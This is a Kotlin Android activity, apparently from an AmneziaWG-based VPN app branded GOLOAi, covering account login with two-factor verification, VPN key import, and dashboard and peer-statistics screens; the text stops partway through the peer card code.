package org.amnezia.awg.activity

import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.res.ColorStateList
import android.graphics.Typeface
import android.graphics.drawable.Animatable
import android.graphics.drawable.GradientDrawable
import android.os.Bundle
import android.text.InputType
import android.view.Gravity
import android.view.View
import android.view.ViewGroup
import android.widget.Button
import android.widget.CheckBox
import android.widget.EditText
import android.widget.ImageView
import android.widget.LinearLayout
import android.widget.ProgressBar
import android.widget.ScrollView
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AlertDialog
import androidx.appcompat.app.AppCompatActivity
import androidx.lifecycle.lifecycleScope
import com.google.android.material.button.MaterialButton
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import org.amnezia.awg.Application
import org.amnezia.awg.R
import org.amnezia.awg.config.Config
import org.amnezia.awg.util.FasonAccount
import org.amnezia.awg.util.GoloAiPalette
import org.amnezia.awg.util.GoloAiTheme
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayInputStream
import java.nio.charset.StandardCharsets
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.TimeZone

class AccountActivity : AppCompatActivity() {
    private lateinit var usernameField: EditText
    private lateinit var passwordField: EditText
    private lateinit var loginButton: Button
    private lateinit var codeField: EditText
    private lateinit var backupCodeCheck: CheckBox
    private lateinit var verifyButton: Button
    private lateinit var statusText: TextView
    private lateinit var statusBadge: TextView
    private lateinit var twoFactorCard: LinearLayout
    private lateinit var dashboardContainer: LinearLayout
    private lateinit var vpnCard: LinearLayout
    private lateinit var vpnContainer: LinearLayout
    private var vpnData: JSONObject? = null
    private val expandedPeers = HashSet<String>()
    private val peerHistory = HashMap<String, JSONObject>()
    private val peerActivity = HashMap<String, JSONObject>()
    private lateinit var usersCard: LinearLayout
    private lateinit var usersContainer: LinearLayout
    private lateinit var logsCard: LinearLayout
    private lateinit var logsContainer: LinearLayout
    private lateinit var paymentsCard: LinearLayout
    private lateinit var paymentsContainer: LinearLayout
    private lateinit var settingsCard: LinearLayout
    private lateinit var settingsContainer: LinearLayout
    private lateinit var devicesCard: LinearLayout
    private lateinit var devicesContainer: LinearLayout
    private var devicesData: JSONObject? = null
    private val expandedDevices = HashSet<String>()
    private val deviceSelectedPage = HashMap<String, String>()
    private val devicePageData = HashMap<String, Any?>()
    private val devicePageErrors = HashMap<String, String>()
    private var usersData: JSONArray? = null
    private var permissionsSchema: JSONObject? = null
    private var logsData: JSONObject? = null
    private var logsStats: JSONObject? = null
    private var logsSearch: String = ""
    private var logsType: String? = null
    private var paymentsData: JSONObject? = null
    private var paymentsStatus: String? = null

    private var pendingChallenge: String? = null
    private var animateIndex = 0

    private val pal: GoloAiPalette by lazy { GoloAiTheme.palette(this) }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(createContentView())
        supportActionBar?.setDisplayHomeAsUpEnabled(true)
        title = "Аккаунт GOLOAi"

        val savedUser = FasonAccount.getUsername(this)
        if (!savedUser.isNullOrEmpty()) usernameField.setText(savedUser)

        if (hasSavedSession()) {
            showLoginForm(false)
            refreshStatus("Проверяем сохранённый вход...")
            validateSavedSession()
        } else {
            showLoginForm(true)
            refreshStatus()
        }

        loginButton.setOnClickListener { doLogin() }
        verifyButton.setOnClickListener { doVerify() }
        findViewById<Button>(VIEW_GET_KEY).setOnClickListener { doGetKey() }
        findViewById<Button>(VIEW_PLANS).setOnClickListener {
            startActivity(Intent(this, PlansActivity::class.java))
        }
        findViewById<Button>(VIEW_LOGOUT).setOnClickListener {
            FasonAccount.clearToken(this)
            passwordField.setText("")
            showLoginForm(true)
            refreshStatus("Вы вышли из аккаунта")
        }
    }

    private fun hasSavedSession(): Boolean = !FasonAccount.getToken(this).isNullOrEmpty()

    private fun showLoginForm(visible: Boolean) {
        val visibility = if (visible) View.VISIBLE else View.GONE
        usernameField.visibility = visibility
        passwordField.visibility = visibility
        loginButton.visibility = visibility
        dashboardContainer.visibility = if (visible) View.GONE else View.VISIBLE
        vpnCard.visibility = if (visible) View.GONE else View.VISIBLE
        updateAdminCards(!visible)
    }

    private fun updateAdminCards(loggedIn: Boolean) {
        usersCard.visibility = if (loggedIn && FasonAccount.hasPermission(this, "users:manage")) View.VISIBLE else View.GONE
        logsCard.visibility = if (loggedIn && FasonAccount.hasPermission(this, "logs:view")) View.VISIBLE else View.GONE
        paymentsCard.visibility = if (loggedIn && FasonAccount.hasPermission(this, "payments:manage")) View.VISIBLE else View.GONE
        settingsCard.visibility = if (loggedIn && FasonAccount.hasPermission(this, "settings:view")) View.VISIBLE else View.GONE
        devicesCard.visibility = if (loggedIn && FasonAccount.hasPermission(this, "device:view")) View.VISIBLE else View.GONE
    }

    private fun loadAdminSections() {
        updateAdminCards(true)
        if (usersCard.visibility == View.VISIBLE) loadUsers()
        if (logsCard.visibility == View.VISIBLE) loadLogs()
        if (paymentsCard.visibility == View.VISIBLE) loadPayments()
        if (settingsCard.visibility == View.VISIBLE) loadSettings()
        if (devicesCard.visibility == View.VISIBLE) loadDevices()
    }

    private fun validateSavedSession() {
        lifecycleScope.launch {
            try {
                val valid = withContext(Dispatchers.IO) { FasonAccount.isSessionValid(this@AccountActivity) }
                if (valid) {
                    refreshStatus("Нажмите «Получить VPN-ключ и импортировать», чтобы загрузить ключ.")
                    loadDashboard()
                    loadVpnPanel()
                    loadAdminSections()
                } else {
                    FasonAccount.clearToken(this@AccountActivity)
                    showLoginForm(true)
                    refreshStatus("Сессия истекла, войдите снова")
                }
            } catch (e: Throwable) {
                refreshStatus("Не удалось проверить сессию: ${e.message ?: "неизвестная ошибка"}")
            }
        }
    }

    override fun onSupportNavigateUp(): Boolean {
        finish()
        return true
    }

    private fun refreshStatus(extra: String? = null) {
        val user = FasonAccount.getUsername(this)
        val token = FasonAccount.getToken(this)
        val logged = !token.isNullOrEmpty() && !user.isNullOrEmpty()
        val base = if (logged) {
            "Вход выполнен: $user"
        } else {
            "Статус: не выполнен вход"
        }
        statusText.text = if (extra.isNullOrEmpty()) base else "$base\n$extra"
        statusBadge.text = if (logged) "Авторизован" else "Не авторизован"
        statusBadge.setTextColor(if (logged) pal.enabledText else pal.disabledText)
        statusBadge.background = pill(if (logged) pal.enabledBg else pal.disabledBg)
    }

    private fun serverUrl(): String = FasonAccount.getServerUrl(this).trim().trimEnd('/')

    private fun setBusy(busy: Boolean) {
        loginButton.isEnabled = !busy
        verifyButton.isEnabled = !busy
        findViewById<Button>(VIEW_GET_KEY).isEnabled = !busy
        findViewById<Button>(VIEW_LOGOUT).isEnabled = !busy
    }

    private fun showTwoFactor(visible: Boolean) {
        twoFactorCard.visibility = if (visible) View.VISIBLE else View.GONE
    }

    private fun completeLogin(username: String, serverUrl: String) {
        FasonAccount.save(this, serverUrl, FasonAccount.getToken(this), username)
        showTwoFactor(false)
        showLoginForm(false)
        pendingChallenge = null
        refreshStatus("Теперь можно получить VPN-ключ.")
        Toast.makeText(this, "Вход выполнен", Toast.LENGTH_SHORT).show()
        setResult(RESULT_OK)
        loadDashboard()
        loadVpnPanel()
        loadAdminSections()
    }

    private fun doLogin() {
        val server = serverUrl()
        val username = usernameField.text.toString().trim()
        val password = passwordField.text.toString()
        if (username.isEmpty() || password.isEmpty()) {
            Toast.makeText(this, "Заполните логин и пароль", Toast.LENGTH_SHORT).show()
            return
        }
        setBusy(true)
        statusText.text = "Вход..."
        lifecycleScope.launch {
            try {
                val outcome = withContext(Dispatchers.IO) {
                    FasonAccount.login(this@AccountActivity, server, username, password)
                }
                when (outcome) {
                    is FasonAccount.LoginOutcome.Success -> completeLogin(outcome.result.username, server)
                    is FasonAccount.LoginOutcome.TwoFactorRequired -> {
                        pendingChallenge = outcome.challenge
                        showTwoFactor(true)
                        statusText.text = "Требуется двухфакторная аутентификация. " +
                                "Введите код из приложения-аутентификатора."
                    }
                }
            } catch (e: Throwable) {
                refreshStatus("Ошибка входа: ${e.message ?: "неизвестная ошибка"}")
            } finally {
                setBusy(false)
            }
        }
    }

    private fun doVerify() {
        val challenge = pendingChallenge
        if (challenge.isNullOrEmpty()) {
            Toast.makeText(this, "Сначала выполните вход", Toast.LENGTH_SHORT).show()
            return
        }
        val server = serverUrl()
        val code = codeField.text.toString().trim()
        if (code.isEmpty()) {
            Toast.makeText(this, "Введите код подтверждения", Toast.LENGTH_SHORT).show()
            return
        }
        val useBackupCode = backupCodeCheck.isChecked
        setBusy(true)
        statusText.text = "Проверяем код..."
        lifecycleScope.launch {
            try {
                val result = withContext(Dispatchers.IO) {
                    FasonAccount.verifyTwoFactor(
                        this@AccountActivity,
                        server,
                        challenge,
                        code,
                        useBackupCode
                    )
                }
                completeLogin(result.username, server)
            } catch (e: Throwable) {
                refreshStatus("Ошибка подтверждения: ${e.message ?: "неизвестная ошибка"}")
            } finally {
                setBusy(false)
            }
        }
    }

    private fun doGetKey() {
        setBusy(true)
        statusText.text = "Получаем VPN-ключ по подписке..."
        lifecycleScope.launch {
            try {
                val key = withContext(Dispatchers.IO) { FasonAccount.fetchVpnKey(this@AccountActivity) }
                val tunnelName = sanitizeName(key.name.ifEmpty { "GOLOAiVPN" })
                val tunnel = withContext(Dispatchers.IO) {
                    val config = Config.parse(ByteArrayInputStream(key.config.toByteArray(StandardCharsets.UTF_8)))
                    try {
                        Application.getTunnelManager().create(tunnelName, config)
                    } catch (e: Throwable) {
                        // If tunnel exists, update its config
                        val existing = Application.getTunnelManager().getTunnels().firstOrNull { it.name == tunnelName }
                        if (existing != null) {
                            Application.getTunnelManager().setTunnelConfig(existing, config)
                            existing
                        } else throw e
                    }
                }
                Application.getTunnelManager().setLastUsedTunnel(tunnel)
                refreshStatus("VPN-ключ получен и импортирован: $tunnelName")
                Toast.makeText(this@AccountActivity, "VPN-ключ импортирован", Toast.LENGTH_LONG).show()
            } catch (e: Throwable) {
                refreshStatus("Ошибка: ${e.message ?: "неизвестная ошибка"}")
            } finally {
                setBusy(false)
            }
        }
    }

    // Tunnel.NAME_PATTERN допускает только [a-zA-Z0-9_=+.-] и не длиннее 15 символов.
    private fun sanitizeName(name: String): String {
        val cleaned = name.replace(Regex("[^a-zA-Z0-9_=+.-]"), "_").trim('_')
        return cleaned.ifEmpty { "GOLOAiVPN" }.take(15)
    }

    // ---- Dashboard (GET /api/dashboard) ----

    private fun loadDashboard() {
        if (!hasSavedSession()) return
        dashboardContainer.removeAllViews()
        dashboardContainer.addView(textView("Загрузка Dashboard...", 13f, pal.textSecondary))
        lifecycleScope.launch {
            try {
                val data = withContext(Dispatchers.IO) { FasonAccount.fetchDashboard(this@AccountActivity) }
                renderDashboard(data)
            } catch (e: Throwable) {
                renderDashboardError(e.message ?: "неизвестная ошибка")
            }
        }
    }

    private fun renderDashboard(data: JSONObject) {
        dashboardContainer.removeAllViews()

        val stats = data.optJSONObject("stats") ?: JSONObject()
        val online = data.optJSONArray("onlineClients") ?: JSONArray()
        val offline = data.optJSONArray("offlineClients") ?: JSONArray()

        val total = stats.optInt("totalClients", online.length() + offline.length())
        val onlineCount = stats.optInt("onlineClients", online.length())
        val offlineCount = stats.optInt("offlineClients", offline.length())
        val onlinePct = if (total > 0) Math.round(onlineCount * 100.0 / total).toInt() else 0
        val memory = if (stats.has("memoryUsage") && !stats.isNull("memoryUsage")) {
            "${stats.optInt("memoryUsage")} MB"
        } else {
            "N/A"
        }

        val headerRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        headerRow.addView(
            textView("Dashboard", 17f, pal.textPrimary, bold = true),
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        headerRow.addView(smallButton("Обновить") {
            loadDashboard()
            loadVpnPanel()
        })
        dashboardContainer.addView(headerRow)
        dashboardContainer.addView(textView("Ваши устройства и состояние системы", 12f, pal.textSecondary))

        val tiles = ArrayList<Triple<String, String, String?>>()
        tiles.add(Triple("Всего устройств", total.toString(), "$onlineCount онлайн"))
        tiles.add(Triple("Онлайн", onlineCount.toString(), if (total > 0) "$onlinePct% парка" else null))
        tiles.add(Triple("Офлайн", offlineCount.toString(), null))
        tiles.add(Triple("Аптайм", formatUptime(stats.optLong("uptime", 0L)), null))
        if (stats.has("totalUsers") && !stats.isNull("totalUsers")) {
            tiles.add(Triple("Пользователи", stats.optInt("totalUsers").toString(), null))
        }
        if (stats.has("totalAdmins") && !stats.isNull("totalAdmins")) {
            tiles.add(Triple("Админы", stats.optInt("totalAdmins").toString(), null))
        }
        tiles.add(Triple("Память", memory, null))
        tiles.add(Triple("Подключения", onlineCount.toString(), null))

        for (i in tiles.indices step 2) {
            val row = LinearLayout(this).apply {
                orientation = LinearLayout.HORIZONTAL
                layoutParams = LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT,
                    ViewGroup.LayoutParams.WRAP_CONTENT
                ).apply { topMargin = dp(8) }
            }
            row.addView(
                statTile(tiles[i]),
                LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f).apply { marginEnd = dp(8) }
            )
            if (i + 1 < tiles.size) {
                row.addView(statTile(tiles[i + 1]), LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f))
            } else {
                row.addView(View(this), LinearLayout.LayoutParams(0, 1, 1f))
            }
            dashboardContainer.addView(row)
        }

        dashboardContainer.addView(
            textView("Статус системы", 15f, pal.textPrimary, bold = true).apply {
                setPadding(0, dp(16), 0, dp(2))
            }
        )
        dashboardContainer.addView(textView("Состояние сервера в реальном времени", 12f, pal.textSecondary))

        val fleetRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(8) }
        }
        fleetRow.addView(
            textView("Устройства онлайн", 12f, pal.textSecondary),
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        fleetRow.addView(textView("$onlineCount / $total", 12f, pal.textPrimary, bold = true))
        dashboardContainer.addView(fleetRow)

        dashboardContainer.addView(progressBar(onlinePct))

        val recent = ArrayList<JSONObject>()
        for (i in 0 until online.length()) online.optJSONObject(i)?.let { recent.add(it) }
        for (i in 0 until offline.length()) offline.optJSONObject(i)?.let { recent.add(it) }

        dashboardContainer.addView(
            textView("Последние устройства", 15f, pal.textPrimary, bold = true).apply {
                setPadding(0, dp(16), 0, dp(2))
            }
        )
        if (recent.isEmpty()) {
            dashboardContainer.addView(
                textView("Устройств пока нет. Соберите и установите APK, чтобы подключить первое устройство.", 12f, pal.textSecondary)
            )
        } else {
            recent.take(5).forEach { dashboardContainer.addView(deviceRow(it)) }
        }
    }

    private fun statTile(tile: Triple<String, String, String?>): View {
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(12), dp(10), dp(12), dp(10))
            background = GradientDrawable().apply {
                shape = GradientDrawable.RECTANGLE
                cornerRadius = dp(14).toFloat()
                setColor(pal.chipBg)
                setStroke(dp(1), pal.cardStroke)
            }
        }
        box.addView(textView(tile.first, 11f, pal.textSecondary))
        box.addView(textView(tile.second, 20f, pal.textPrimary, bold = true))
        tile.third?.let { box.addView(textView(it, 11f, pal.textSecondary)) }
        return box
    }

    private fun deviceRow(device: JSONObject): View {
        val model = device.optString("deviceModel").ifEmpty { "Unknown" }
        val brand = device.optString("deviceBrand")
        val ip = device.optString("ip")
        val subtitle = listOf(brand, ip).filter { it.isNotEmpty() }.joinToString(" · ").ifEmpty { "—" }
        val isOnline = device.optBoolean("online", false)

        val row = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
            setPadding(0, dp(8), 0, dp(8))
        }
        val column = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        column.addView(textView(model, 14f, pal.textPrimary, bold = true))
        column.addView(textView(subtitle, 12f, pal.textSecondary))
        row.addView(column, LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f))
        row.addView(
            badge(
                if (isOnline) "Онлайн" else "Офлайн",
                if (isOnline) pal.enabledBg else pal.disabledBg,
                if (isOnline) pal.enabledText else pal.disabledText
            )
        )
        return row
    }

    private fun renderDashboardError(message: String) {
        dashboardContainer.removeAllViews()
        dashboardContainer.addView(textView("Не удалось загрузить Dashboard", 15f, pal.textPrimary, bold = true))
        dashboardContainer.addView(textView(message, 12f, pal.textSecondary))
        dashboardContainer.addView(secondaryButton(VIEW_DASHBOARD_REFRESH, "Повторить") { loadDashboard() })
    }

    private fun formatUptime(seconds: Long): String {
        val days = seconds / 86400
        val hours = (seconds % 86400) / 3600
        val minutes = (seconds % 3600) / 60
        return when {
            days > 0 -> "${days}д ${hours}ч"
            hours > 0 -> "${hours}ч ${minutes}м"
            else -> "${minutes}м"
        }
    }

    // ---- VPN Panel (GET /vpn-panel/v1/*) ----

    private fun loadVpnPanel() {
        if (!hasSavedSession()) return
        vpnContainer.removeAllViews()
        vpnContainer.addView(textView("Загрузка VPN Panel...", 13f, pal.textSecondary))
        lifecycleScope.launch {
            try {
                val data = withContext(Dispatchers.IO) { FasonAccount.fetchVpnPanel(this@AccountActivity) }
                renderVpnPanel(data)
            } catch (e: Throwable) {
                renderVpnError(e.message ?: "неизвестная ошибка")
            }
        }
    }

    private fun renderVpnPanel(data: JSONObject) {
        vpnData = data
        vpnContainer.removeAllViews()

        val peersRoot = data.optJSONObject("peers") ?: JSONObject()
        val peers = peersRoot.optJSONArray("peers") ?: JSONArray()
        val poller = peersRoot.optJSONObject("poller") ?: JSONObject()
        val agentError = peersRoot.optString("agentError")
        val subscriptionActive = peersRoot.optBoolean("subscriptionActive", true)
        val canCreateKeys = peersRoot.optBoolean("canCreateKeys", false)
        val maxKeys = peersRoot.optInt("maxKeys", 0)
        val summary = data.optJSONObject("summary") ?: JSONObject()
        val interfaces = (data.optJSONObject("interfaces") ?: JSONObject()).optJSONArray("interfaces") ?: JSONArray()
        val health = data.optJSONObject("health") ?: JSONObject()
        val agentOk = agentError.isEmpty() && health.length() > 0 && health.optString("status") != "error"

        val now = System.currentTimeMillis()
        val onlineWindow = 3 * 60 * 1000L
        var onlineCount = 0
        var enabledCount = 0
        var totalTraffic = 0L
        var rxTotal = 0L
        var txTotal = 0L
        for (i in 0 until peers.length()) {
            val peer = peers.optJSONObject(i) ?: continue
            if (peer.optInt("enabled", 1) != 0) enabledCount++
            val handshake = parseTime(peer.optString("latestHandshake"))
            if (handshake > 0 && now - handshake < onlineWindow) onlineCount++
            val rx = peer.optLong("transferRx", 0L)
            val tx = peer.optLong("transferTx", 0L)
            rxTotal += rx
            txTotal += tx
            totalTraffic += rx + tx
        }
        val onlinePct = if (peers.length() > 0) Math.round(onlineCount * 100.0 / peers.length()).toInt() else 0

        val headerRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        headerRow.addView(
            textView("VPN Panel", 17f, pal.textPrimary, bold = true),
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        headerRow.addView(smallButton("Обновить") { loadVpnPanel() })
        if (canCreateKeys && maxKeys > 0) {
            headerRow.addView(smallButton("Новый пир") { showCreatePeerDialog(interfaceNamesOf(interfaces)) })
        }
        vpnContainer.addView(headerRow)
        vpnContainer.addView(textView("WireGuard-сервер, пиры и трафик", 12f, pal.textSecondary))

        if (!subscriptionActive) {
            vpnContainer.addView(
                textView(
                    "Требуется подписка: создание и включение VPN-ключей заблокировано до оплаты.",
                    12f,
                    pal.accent
                ).apply { setPadding(0, dp(8), 0, 0) }
            )
        }

        val interfaceNames = buildList {
            for (i in 0 until interfaces.length()) add(interfaces.optString(i))
        }
        val tiles = listOf(
            Triple("Всего пиров", peers.length().toString(), "$enabledCount включено"),
            Triple("Онлайн сейчас", onlineCount.toString(), if (peers.length() > 0) "$onlinePct% пиров" else null),
            Triple("Трафик", fmtBytes(totalTraffic), "↓ ${fmtBytes(rxTotal)} · ↑ ${fmtBytes(txTotal)}"),
            Triple("Интерфейсы", interfaces.length().toString(), interfaceNames.joinToString(", ").ifEmpty { "—" })
        )
        addTileGrid(tiles)

        vpnContainer.addView(
            textView("Статус сервера", 15f, pal.textPrimary, bold = true).apply {
                setPadding(0, dp(16), 0, dp(2))
            }
        )
        vpnContainer.addView(textView("AmneziaWG-агент и поллер", 12f, pal.textSecondary))

        val statusRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(8) }
        }
        statusRow.addView(
            textView("Пиры онлайн  $onlineCount / ${peers.length()}", 12f, pal.textSecondary),
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        statusRow.addView(
            badge(
                if (agentOk) "Работает" else "Недоступен",
                if (agentOk) pal.enabledBg else pal.disabledBg,
                if (agentOk) pal.enabledText else pal.disabledText
            )
        )
        vpnContainer.addView(statusRow)
        vpnContainer.addView(progressBar(onlinePct))

        val pollerTiles = listOf(
            "Включено" to enabledCount.toString(),
            "Отключено" to (peers.length() - enabledCount).toString(),
            "Интервал опроса" to "${poller.optInt("intervalSeconds", 30)}с",
            "Последний опрос" to ageText(parseTime(poller.optString("lastPoll")))
        )
        for (i in pollerTiles.indices step 2) {
            val row = LinearLayout(this).apply {
                orientation = LinearLayout.HORIZONTAL
                layoutParams = LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT,
                    ViewGroup.LayoutParams.WRAP_CONTENT
                ).apply { topMargin = dp(8) }
            }
            row.addView(
                metricTile(pollerTiles[i].first, pollerTiles[i].second),
                LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f).apply { marginEnd = dp(8) }
            )
            if (i + 1 < pollerTiles.size) {
                row.addView(
                    metricTile(pollerTiles[i + 1].first, pollerTiles[i + 1].second),
                    LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
                )
            } else {
                row.addView(View(this), LinearLayout.LayoutParams(0, 1, 1f))
            }
            vpnContainer.addView(row)
        }

        val pollerError = poller.optString("lastError")
        if (pollerError.isNotEmpty()) {
            vpnContainer.addView(textView("Поллер: $pollerError", 12f, pal.textSecondary).apply { setPadding(0, dp(6), 0, 0) })
        }
        if (agentError.isNotEmpty()) {
            vpnContainer.addView(textView("Агент: $agentError", 12f, pal.textSecondary).apply { setPadding(0, dp(6), 0, 0) })
        }
        if (interfaceNames.isNotEmpty()) {
            val row = LinearLayout(this).apply {
                orientation = LinearLayout.HORIZONTAL
                gravity = Gravity.CENTER_VERTICAL
                layoutParams = LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT,
                    ViewGroup.LayoutParams.WRAP_CONTENT
                ).apply { topMargin = dp(8) }
            }
            row.addView(
                textView("Интерфейсы", 11f, pal.textSecondary),
                LinearLayout.LayoutParams(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
                    marginEnd = dp(8)
                }
            )
            interfaceNames.forEach { name -> row.addView(badge(name, pal.chipBg, pal.chipText)) }
            vpnContainer.addView(row)
        }

        vpnContainer.addView(
            textView("Топ по трафику", 15f, pal.textPrimary, bold = true).apply {
                setPadding(0, dp(16), 0, dp(2))
            }
        )
        if (peers.length() == 0 || totalTraffic == 0L) {
            vpnContainer.addView(textView("Данные о трафике появятся после первого опроса.", 12f, pal.textSecondary))
        } else {
            val top = (0 until peers.length()).mapNotNull { peers.optJSONObject(it) }
                .sortedByDescending { it.optLong("transferRx", 0L) + it.optLong("transferTx", 0L) }
                .take(3)
            for (peer in top) {
                val bytes = peer.optLong("transferRx", 0L) + peer.optLong("transferTx", 0L)
                val pct = Math.max(2, Math.round(bytes * 100.0 / totalTraffic).toInt())
                val row = LinearLayout(this).apply {
                    orientation = LinearLayout.HORIZONTAL
                    layoutParams = LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT,
                        ViewGroup.LayoutParams.WRAP_CONTENT
                    ).apply { topMargin = dp(8) }
                }
                row.addView(
                    textView(peerLabel(peer), 12f, pal.textPrimary),
                    LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
                )
                row.addView(textView(fmtBytes(bytes), 12f, pal.textSecondary))
                vpnContainer.addView(row)
                vpnContainer.addView(progressBar(pct))
            }
        }

        vpnContainer.addView(
            textView("Пиры (${peers.length()})", 15f, pal.textPrimary, bold = true).apply {
                setPadding(0, dp(16), 0, dp(4))
            }
        )
        val canManage = FasonAccount.hasPermission(this, "vpn:access") || FasonAccount.isAdmin(this)
        if (peers.length() == 0) {
            val hint = if (canCreateKeys && maxKeys > 0) {
                "Создайте первый ключ, чтобы подключить устройство к VPN-серверу."
            } else {
                "Ваш активный пакет не включает создание VPN-ключей."
            }
            vpnContainer.addView(textView("Пиров VPN пока нет. $hint", 12f, pal.textSecondary))
        } else {
            for (i in 0 until peers.length()) {
                val peer = peers.optJSONObject(i) ?: continue
                vpnContainer.addView(peerCard(peer, summary.optJSONObject(peer.optString("publicKey")), canManage))
            }
        }
    }

    private fun addTileGrid(tiles: List<Triple<String, String, String?>>) {
        for (i in tiles.indices step 2) {
            val row = LinearLayout(this).apply {
                orientation = LinearLayout.HORIZONTAL
                layoutParams = LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT,
                    ViewGroup.LayoutParams.WRAP_CONTENT
                ).apply { topMargin = dp(8) }
            }
            row.addView(
                statTile(tiles[i]),
                LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f).apply { marginEnd = dp(8) }
            )
            if (i + 1 < tiles.size) {
                row.addView(statTile(tiles[i + 1]), LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f))
            } else {
                row.addView(View(this), LinearLayout.LayoutParams(0, 1, 1f))
            }
            vpnContainer.addView(row)
        }
    }

    private fun peerCard(peer: JSONObject, summary: JSONObject?, canManage: Boolean): View {
        val publicKey = peer.optString("publicKey")
        val enabled = peer.optInt("enabled", 1) != 0
        val handshake = parseTime(peer.optString("latestHandshake"))
        val online = handshake > 0 && System.currentTimeMillis() - handshake < 3 * 60 * 1000L
        val profile = peer.optString("profile", "adult")

        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(12), dp(12), dp(12), dp(12))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(8) }
            background = GradientDrawable().apply {
                shape = GradientDrawable.RECTANGLE
                cornerRadius = dp(14).toFloat()
                setColor(pal.chipBg)
                setStroke(dp(1), pal.cardStroke)
            }
        }

        box.addView(textView(peerLabel(peer), 14f, pal.textPrimary, bold = true))
        val subtitle = listOf(peer.optString("address"), peer.optString("interface"))
            .filter { it.isNotEmpty() }
            .joinToString(" · ")
            .ifEmpty { shortKey(publicKey) }
        box.addView(textView(subtitle, 11f, pal.textSecondary))
        box.addView(textView("IP: ${peer.optString("ip").ifEmpty { "—" }}", 11f, pal.textSecondary))

        val badges = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setPadding(0, dp(6), 0, 0)
        }
        if (online && enabled) {
            badges.addView(
                badge("Онлайн", pal.enabledBg, pal.enabledText),
                LinearLayout.LayoutParams(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
                    marginEnd = dp(6)
                }
            )
        }
        badges.addView(
            badge(
                if (enabled) "Включён" else "Отключён",
                if (enabled) pal.enabledBg else pal.disabledBg,
                if (enabled) pal.enabledText else pal.disabledText
            ),
            LinearLayout.LayoutParams(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
                marginEnd = dp(6)
            }
        )
        badges.addView(
            badge(
                if (profile == "child") "Детский" else "Взрослый",
                pal.badgeBg,
                pal.badgeText
            )
        )
        box.addView(badges)

        val day = summary?.optJSONObject("day")
        val week = summary?.optJSONObject("week")
        val month = summary?.optJSONObject("month")
        val metrics = listOf(
            "Всего" to fmtBytes(peer.optLong("transferRx", 0L) + peer.optLong("transferTx", 0L)),
            "Сегодня" to fmtBytes(periodBytes(day)),
            "Неделя" to fmtBytes(periodBytes(week)),
            "Месяц" to fmtBytes(periodBytes(month)),
            "Онлайн сегодня" to fmtDuration(day?.optLong("onlineSeconds", 0L) ?: 0L),
            "Онлайн месяц" to fmtDuration(month?.optLong("onlineSeconds", 0L) ?: 0L)
        )
        for (i in metrics.indices step 3) {
            val row = LinearLayout(this).apply {
                orientation = LinearLayout.HORIZONTAL
                layoutParams = LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT,
                    ViewGroup.LayoutParams.WRAP_CONTENT
                ).apply { topMargin = dp(8) }
            }
            for (j in 0 until 3) {
                val idx = i + j
                val params = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
                if (j < 2) params.marginEnd = dp(6)
                if (idx < metrics.size) {
                    row.addView(metricTile(metrics[idx].first, metrics[idx].second), params)
                } else {
                    row.addView(View(this), params)
                }
            }
            box.addView(row)
        }

